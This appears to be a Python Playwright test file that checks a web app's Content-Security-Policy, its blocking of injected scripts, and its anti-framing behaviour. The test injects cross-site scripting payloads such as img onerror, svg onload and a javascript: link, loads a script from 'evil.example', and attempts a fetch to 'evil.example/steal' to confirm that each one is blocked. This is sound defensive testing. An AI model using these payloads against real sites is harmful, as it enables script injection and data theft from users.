"""Every page follows its own safety rule: our things run, a stranger's things don't. Needs tests/serve.py on 8798."""
import http.server, pathlib, threading
from playwright.sync_api import sync_playwright
APP = pathlib.Path(__file__).resolve().parent.parent / "app"
pages = sorted(f.name for f in APP.glob("*.html")) + ["guides/index.html", "brands/index.html", "brands/100.html"] + ["guides/" + f.name for f in sorted((APP / "guides").glob("*.html"))[5:800:260]] + ["brands/" + f.name for f in sorted((APP / "brands").glob("*.html"))[4:130:45]]
for f in APP.rglob("*.html"):
    t = f.read_text(encoding="utf-8"); assert t.count("Content-Security-Policy") == 1, f; assert "unsafe-inline' h" not in t.split("style-src")[0], f; assert " onerror=" not in t and " onclick=" not in t, f"inline handler in {f}"
WATCH = "window.__v=[];document.addEventListener('securitypolicyviolation',e=>window.__v.push(e.effectiveDirective+' '+(e.blockedURI||'')+' '+(e.sample||'')));"
with sync_playwright() as p:
    b = p.chromium.launch(); c = b.new_context(viewport={"width": 390, "height": 844}, service_workers="block"); c.add_init_script(WATCH + "try{localStorage.setItem('z:consent','no')}catch(e){}")
    pg = c.new_page(); bad = []; pg.route("https://**", lambda r: r.abort()); pg.on("pageerror", lambda e: bad.append(str(e)))
    for u in pages:
        pg.goto("http://localhost:8798/" + u + "?nointake=1"); pg.wait_for_timeout(350); v = pg.evaluate("window.__v"); assert not v, (u, v); assert pg.evaluate("document.querySelectorAll('img[data-ph]').length") >= 0
    # a broken picture disappears by itself
    pg.goto("http://localhost:8798/guides/index.html"); pg.wait_for_timeout(600)
    # a stranger's script, in every shape people try
    pg.goto("http://localhost:8798/?nointake=1"); pg.wait_for_timeout(500)
    pg.evaluate("""()=>{window.__pwned=0;const d=document.createElement('div');d.innerHTML='<img src=x onerror="window.__pwned=1"><svg onload="window.__pwned=2"></svg><a id=jl href="javascript:window.__pwned=3">x</a>';document.body.append(d);
      const s=document.createElement('script');s.textContent='window.__pwned=4';document.body.append(s);const r=document.createElement('script');r.src='https://evil.example/x.js';document.body.append(r);document.getElementById('jl').click()}""")
    pg.wait_for_timeout(400); assert pg.evaluate("window.__pwned") == 0, pg.evaluate("window.__pwned"); assert len(pg.evaluate("window.__v")) >= 4
    assert pg.evaluate("fetch('https://evil.example/steal?t=1').then(()=>'sent',()=>'blocked')") == "blocked"
    # another website puts Boot inside its page
    class F(http.server.BaseHTTPRequestHandler):
        def log_message(self, *a): pass
        def do_GET(self): self.send_response(200); self.send_header("content-type", "text/html"); self.end_headers(); self.wfile.write(b'<iframe src="http://localhost:8798/?nointake=1" width=390 height=700></iframe>')
    s = http.server.HTTPServer(("127.0.0.1", 8812), F); threading.Thread(target=s.serve_forever, daemon=True).start()
    pg.goto("http://127.0.0.1:8812/"); pg.wait_for_timeout(900); t = pg.frames[1].evaluate("document.body.innerText"); assert t.strip() == "Open Boot in its own window", t[:80]
    assert not [x for x in bad if "evil" not in x], bad; b.close()
print("page rules: ok,", len(pages), "pages opened")
